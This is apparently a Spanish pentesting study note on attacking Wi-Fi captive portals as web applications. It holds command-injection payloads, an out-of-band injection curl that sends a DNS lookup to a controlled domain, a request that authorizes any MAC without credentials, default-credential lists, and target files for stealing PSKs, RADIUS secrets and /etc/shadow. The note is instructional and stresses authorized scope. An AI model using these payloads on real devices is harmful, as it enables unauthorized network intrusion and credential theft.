---
tags:
  - Wi-Fi/Portales-Cautivos
  - Pentesting/Explotacion
Descripción: "El portal como aplicación web: qué buscar primero, por qué un router con portal es el peor código del edificio, y dónde está la frontera con la red interna"
Fecha de actualización: 2026-12-16
Nota previa: "[[04 - Túneles sobre lo que el portal deja pasar]]"
Nota siguiente: "[[06 - Evil twin contra una red con portal]]"
Area: "[[Portales cautivos.base|Portales cautivos]]"
---

Cuando los bypass de red fallan, queda atacar el portal como lo que también es: una aplicación web. <mark style="background: #ADCCFFA6;">Y suele ser una aplicación web peor que la media</mark>, porque vive en el firmware de un router o en un appliance que nadie actualiza, escrita para funcionar en un navegador cautivo con JavaScript mínimo.

La diferencia con una auditoría web normal es **dónde está alojada**: el portal corre *dentro* del perímetro que protege.

# Por qué el código es malo

| Causa | Efecto |
| ----- | ------ |
| Vive en el firmware del AP o del controlador | Se parchea cuando se actualiza el firmware, es decir, nunca |
| Tiene que funcionar sin conectividad | Todo es local, sin CDN ni dependencias externas |
| Está escrito en C o PHP antiguo sobre `lighttpd`/`busybox` | <mark style="background: #FFB86CA6;">Inyección de comandos y desbordamientos reales</mark> |
| El navegador cautivo tiene un motor reducido | Las defensas de cliente (CSP, SameSite) a menudo se omiten |
| Nadie lo considera "expuesto" | No entra en el alcance de los escaneos del cliente |

La tercera fila es la que da los hallazgos graves: <mark style="background: #FF5582A6;">un portal que pase el usuario a un comando del sistema para añadir una regla de `iptables` da ejecución de comandos como root en el propio AP</mark>, que es el dispositivo que separa invitados de la red interna.

# El orden de ataque

```mermaid
graph TD
    A["Portal accesible"] --> B["1· Lógica de autenticación<br/>en el CLIENTE"]
    B --> C["2· Parámetros de la<br/>redirección UAM"]
    C --> D["3· Inyección de comandos<br/>en los campos"]
    D --> E["4· Credenciales por<br/>defecto del panel"]
    E --> F["5· SQLi, LFI, upload"]
    F --> G["6· CVE del firmware"]
```

El orden no es arbitrario: va de lo que cuesta un minuto a lo que cuesta una tarde.

## 1 · Autenticación en el cliente

El fallo más vergonzoso y más frecuente en portales de router doméstico y de hotel pequeño: la comprobación de la contraseña está **en el JavaScript de la página**.

```shell-session
$ curl -s http://192.168.1.1/login.html | grep -iE "password|==|md5|if\s*\("
```

Si aparece la contraseña, su hash, o un `if (pass == "...")`, el portal está abierto. Y aunque no esté, suele valer con saltarse el formulario y llamar directamente al endpoint que autoriza:

```shell-session
$ curl -s -X POST http://192.168.1.1/cgi-bin/auth \
      -d "action=authorize&mac=3C:22:FB:A1:B2:C3"
```

<mark style="background: #8000E1A6;">Si ese endpoint no comprueba de dónde viene la petición, autoriza cualquier MAC sin credencial ninguna</mark>. Es el equivalente de red al bypass de autenticación por acceso directo descrito en [[08 - Bypass de autenticación - acceso directo]].

## 2 · Los parámetros de la redirección

La URL a la que el NAS redirige lleva la identidad del cliente en claro:

```http
GET /login?res=notyet&uamip=192.168.182.1&uamport=3990&mac=3C-22-FB-A1-B2-C3&challenge=9a1f2b... HTTP/1.1
```

| Parámetro | Manipulación |
| --------- | ------------ |
| `mac` | **La MAC que se autorizará**: cambiarla por la de otro |
| `uamip`, `uamport` | A dónde envía el portal la confirmación: apuntarlo a tu host |
| `challenge` | Reutilizarlo: ¿hay protección contra reproducción? |
| `userurl` | Destino tras autenticar: candidato a *open redirect* |

La fila de `uamip` es la más interesante y la menos probada: si el portal acepta a dónde mandar la confirmación de autorización, se le puede hacer hablar con un NAS falso, o con otro NAS real. El método sistemático está en [[09 - Bypass de autenticación - modificación de parámetros]].

## 3 · Inyección de comandos

Los campos que el portal pasa a un script del sistema:

```text
usuario'; id #
usuario$(id)
usuario`id`
usuario|id
usuario;ping -c 3 10.0.0.5;
```

<mark style="background: #FFB8EBA6;">La prueba fiable en un portal es **fuera de banda**, no por la respuesta</mark>: el portal rara vez devuelve la salida del comando, pero un `ping` o una consulta DNS hacia un host controlado se ve. Y el canal DNS está abierto por definición en un portal cautivo, lo que lo hace el detector perfecto.

```shell-session
$ curl -s -X POST http://192.168.1.1/cgi-bin/auth \
      --form-string 'user=x`nslookup oob-$(date +%s).midominio.net`' -d 'pass=x'
```

Si el servidor autoritativo registra esa consulta, hay ejecución de comandos. El repertorio completo está en el área web; aquí lo específico es **dónde** se consigue: en el dispositivo de borde.

## 4 · Credenciales por defecto

El portal y el panel de administración del AP suelen convivir en el mismo servidor web:

```shell-session
$ curl -s -o /dev/null -w "%{http_code}\n" http://192.168.1.1/admin/
$ curl -s -u admin:admin http://192.168.1.1/admin/ | head -5
```

| Combinación | Dónde |
| ----------- | ----- |
| `admin:admin`, `admin:password` | Routers de consumo |
| `admin:<en la pegatina>` | Los modernos; si se tiene acceso físico, listo |
| `root:<vacía>` | Firmware antiguo |
| `cisco:cisco`, `ubnt:ubnt` | Equipo profesional sin configurar |

<mark style="background: #FF5582A6;">Entrar en el panel del AP es un hallazgo de severidad alta por sí solo</mark>: desde ahí se ve la configuración de todos los SSID, incluidas las PSK en claro y el secreto del RADIUS.

## 5 y 6 · El resto

SQLi, LFI y subida de ficheros se tratan igual que en cualquier aplicación web, con una diferencia: el objetivo de la LFI en un portal es concreto y conocido.

| Fichero | Qué contiene |
| ------- | ------------ |
| `/etc/config/wireless` (OpenWrt) | **PSK de todos los SSID, en claro** |
| `/tmp/chilli.conf` | Secreto del RADIUS |
| `/etc/hostapd/hostapd.conf` | `wpa_passphrase`, `sae_password` |
| `/var/log/messages` | Sesiones, MAC, credenciales registradas |
| `/etc/shadow` | Hash de root del dispositivo |

El primero es el objetivo real: <mark style="background: #8000E1A6;">la PSK de la red corporativa suele estar en el mismo fichero que la de la red de invitados</mark>. Una LFI en el portal de la red de invitados entrega la clave de la red que el portal debía proteger.

La metodología de LFI está en [[00 - Introducción a File Inclusion]]; la de SQLi en su área; aquí lo que aporta valor es saber **qué leer** cuando se consigue.

# El salto que de verdad importa

```mermaid
graph LR
    A["Portal vulnerable"] --> B["Ejecución en el AP<br/>o en el controlador"]
    B --> C["Credenciales de<br/>todos los SSID"]
    B --> D["Secreto del RADIUS"]
    B --> E["El AP está en AMBAS<br/>VLAN por definición"]
    E --> F["Pivote a la red interna"]
```

<mark style="background: #FFB86CA6;">La caja que aplica la separación entre invitados y corporativa está, necesariamente, conectada a las dos</mark>. Comprometerla no es saltarse el portal: es saltarse la segmentación. Ése es el hallazgo que cambia el informe de severidad media a crítica, y el que justifica que el portal entre en el alcance de la auditoría.

El camino hacia la red interna desde la de invitados está en [[02 - Redes guest y portales cautivos]].

# Alcance

> [!danger]+ Esto deja de ser una prueba de Wi-Fi
> Atacar la aplicación del portal es atacar un dispositivo de infraestructura del cliente, con riesgo real de dejarlo inoperativo (un desbordamiento mal medido tira el AP y con él la red). <mark style="background: #FF5582A6;">Tiene que estar explícitamente dentro del alcance</mark>, y lo razonable es acordar una ventana y un procedimiento de recuperación antes de probar nada destructivo.
>
> La enumeración —versión, endpoints, credenciales por defecto, lógica de cliente— es segura. La inyección y los desbordamientos no.

> [!info]+ Fuentes de esta nota
> Parámetros `res`, `uamip`, `uamport`, `mac`, `challenge` y `userurl` de la redirección UAM, de la documentación de [CoovaChilli](https://coova.github.io/). Rutas de `/etc/config/wireless` en OpenWrt, de la [documentación de OpenWrt](https://openwrt.org/docs/guide-user/network/wifi/basic). Directivas `wpa_passphrase` y `sae_password`, del `hostapd.conf` de hostap 2.12. Las técnicas de inyección y de LFI se tratan en profundidad en el área de Hacking web del vault; aquí sólo se adapta el objetivo.
